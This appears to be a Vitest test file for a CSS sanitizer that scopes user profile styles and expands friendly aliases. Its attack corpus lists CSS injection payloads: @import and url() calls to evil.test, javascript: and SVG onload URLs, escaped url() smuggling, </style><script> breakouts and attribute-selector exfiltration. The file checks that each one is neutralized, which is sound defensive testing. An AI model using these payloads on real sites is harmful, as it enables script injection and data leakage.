import { describe, expect, it } from "vitest";
import { css, externalUrls, MEDIA } from "./helpers.js";

describe("scoping and aliases", () => {
  it("maps body/html/:root/profile to the profile root", () => {
    const { css: out } = css("body{color:red} html{color:blue} :root{--x:1} profile{margin:0}");
    expect(out).toBe(".sc-root{color:red}.sc-root{color:blue}.sc-root{--x:1}.sc-root{margin:0}");
  });
  it("prefixes every other selector with .sc-root", () => {
    expect(css("a:hover, div > p, *{color:red}").css).toBe(".sc-root a:hover,.sc-root div>p,.sc-root *{color:red}");
  });
  it("turns container type names into hooks and #ids into box ids", () => {
    expect(css("top8 .friend-name, #my-song{color:red}").css).toBe(".sc-root .sc-t-top8 .friend-name,.sc-root #u-my-song{color:red}");
  });
  it("scopes inside @media, @supports and @container", () => {
    expect(css("@media (max-width:600px){p{color:red}}").css).toBe("@media (max-width:600px){.sc-root p{color:red}}");
    expect(css("@supports (display:grid){p{display:grid}}").css).toContain(".sc-root p");
  });
  it("expands friendly aliases into real CSS", () => {
    const out = css("p{glitter:url(https://x.test/stars.gif); rounded:8px; text-glow:hotpink; blink:on}").css;
    expect(out).toContain(`background-image:url(${MEDIA}/image/`);
    expect(out).toContain("background-repeat:repeat");
    expect(out).toContain("border-radius:8px");
    expect(out).toContain("text-shadow:0 0 4px hotpink,0 0 10px hotpink");
    expect(out).toContain("animation:sc-blink 1s step-end infinite");
  });
  it("keeps !important through aliases", () => {
    expect(css("p{rounded:4px !important}").css).toBe(".sc-root p{border-radius:4px!important}");
  });
  it("allows keyframes, font-face and custom properties", () => {
    const out = css(
      "@keyframes spin{to{transform:rotate(360deg)}} @font-face{font-family:Fancy;src:url(https://f.test/a.woff2) format('woff2')} .x{--glow:0 0 4px red;text-shadow:var(--glow)}",
    ).css;
    expect(out).toContain("@keyframes spin{to{transform:rotate(360deg)}}");
    expect(out).toContain(`src:url(${MEDIA}/font/`);
    expect(out).toContain("text-shadow:var(--glow)");
  });
});

describe("validation", () => {
  it("drops unknown properties and invalid values with a friendly warning", () => {
    const r = css("p{colr:red;color:blorp;width:10px}");
    expect(r.css).toBe(".sc-root p{width:10px}");
    expect(r.diagnostics.map((d) => d.message).join("\n")).toMatch(/colr.*recognize[\s\S]*blorp/);
  });
  it("rejects oversized input", () => {
    const r = css("p{color:red}".repeat(20000));
    expect(r.css).toBe("");
    expect(r.diagnostics[0].level).toBe("error");
  });
  it("caps selector length", () => {
    expect(css("a " + "b ".repeat(30) + "{color:red}").css).toBe("");
  });
});

// Each entry is an attack; after compiling, nothing dangerous may survive.
const ATTACKS: [string, string][] = [
  ["@import", "@import url(https://evil.test/x.css); p{color:red}"],
  ["@import string", '@import "https://evil.test/x.css";'],
  ["javascript url", "p{background:url(javascript:alert(1))}"],
  ["data url", "p{background:url(data:image/svg+xml,<svg onload=alert(1)>)}"],
  ["protocol-relative", "p{background:url(//evil.test/x.png)}"],
  ["escaped url()", "p{background:u\\72l(https://evil.test/x.png)}"],
  ["escaped url() 2", "p{background:\\75 rl(https://evil.test/x.png)}"],
  ["expression", "p{width:expression(alert(1))}"],
  ["behavior", "p{behavior:url(https://evil.test/x.htc)}"],
  ["-moz-binding", "p{-moz-binding:url(https://evil.test/x.xml#x)}"],
  ["custom property url smuggling", "p{--x:url(https://evil.test/track.gif);background:var(--x)}"],
  ["image-set string", 'p{background-image:image-set("https://evil.test/a.png" 1x)}'],
  ["-webkit-image-set string", 'p{background-image:-webkit-image-set("https://evil.test/a.png" 1x)}'],
  ["cursor", "p{cursor:url(https://evil.test/c.cur),auto}"],
  ["list-style", "li{list-style:url(https://evil.test/b.png)}"],
  ["border-image", "p{border-image:url(https://evil.test/b.png) 30 round}"],
  ["mask", "p{mask-image:url(https://evil.test/m.svg)}"],
  ["content url", "p::before{content:url(https://evil.test/c.png)}"],
  ["font-face", "@font-face{font-family:x;src:url(https://evil.test/f.woff)}"],
  ["@namespace", "@namespace svg url(http://www.w3.org/2000/svg);"],
  ["@page", "@page{margin:0}"],
  ["@layer", "@layer x{p{color:red}}"],
  ["style breakout in string", 'p::after{content:"</style><script>alert(1)</script>"}'],
  ["style breakout in comment", "/* </style><script>alert(1)</script> */ p{color:red}"],
  ["style breakout in ident", "p{font-family:\\3c/style\\3e}"],
  ["attr() as value", "p{width:attr(data-w px)}"],
  ["nested @import in @media", "@media all{@import url(https://evil.test/x.css);}"],
  ["url in media prelude", "@media (min-width:1px) and url(https://evil.test/x){p{color:red}}"],
  ["blocked asset", "p{background:url(https://x.test/blocked.png)}"],
  ["element()", "p{background:element(#foo)}"],
  ["[value] selector", "input[value^=a]{background:red}"],
  ["namespace selector", "svg|a{color:red}"],
  ["fragment with path", "p{filter:url(#a/../../x)}"],
];

describe("attack corpus", () => {
  for (const [name, source] of ATTACKS) {
    it(`neutralizes: ${name}`, () => {
      const { css: out } = css(source);
      expect(externalUrls(out)).toEqual([]);
      expect(out).not.toMatch(/<\/?(style|script)/i);
      expect(out).not.toMatch(/@import|@namespace|@page|@layer|expression|behavior|binding|javascript:/i);
      expect(out).not.toContain("evil.test/");
    });
  }
  it("re-hosts rather than drops ordinary remote images", () => {
    const { css: out } = css("p{background:url(https://x.test/bg.gif)}");
    expect(out).toBe(`.sc-root p{background:url(${MEDIA}/image/https%3A%2F%2Fx.test%2Fbg.gif)}`);
  });
  it("keeps same-document fragment references", () => {
    expect(css("p{filter:url(#glow)}").css).toBe(".sc-root p{filter:url(#glow)}");
  });
  it("allows attr() in content", () => {
    expect(css("p::after{content:attr(title)}").css).toBe(".sc-root p::after{content:attr(title)}");
  });
});
